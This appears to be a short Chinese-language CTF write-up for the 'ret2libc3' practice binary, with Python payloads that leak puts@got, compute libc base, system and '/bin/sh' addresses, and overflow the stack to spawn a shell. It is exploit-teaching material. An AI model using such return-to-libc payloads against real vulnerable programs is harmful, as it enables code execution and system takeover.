# 漏洞分析报告: ret2libc3

## 漏洞类型
**ret2libc Stage 3** - 需要泄漏libc地址

## 分析
- 没有直接的system地址
- 没有"/bin/sh"字符串
- 需要泄漏libc并计算地址

## 利用步骤

### Stage 1: 泄漏libc
```python
payload = flat([
    'A'*112,
    puts_plt,       # 调用puts
    pop_ret,        # 返回地址
    puts_got,       # 参数: 泄漏puts@got
    main_addr       # 返回main继续利用
])
```

### Stage 2: 计算地址
```python
libc_base = leaked_puts - libc.symbols['puts']
system_addr = libc_base + libc.symbols['system']
binsh_addr = libc_base + next(libc.search(b'/bin/sh'))
```

### Stage 3: 获取shell
```python
payload = flat(['A'*112, system_addr, 0xdeadbeef, binsh_addr])
```

## 难度: 中级
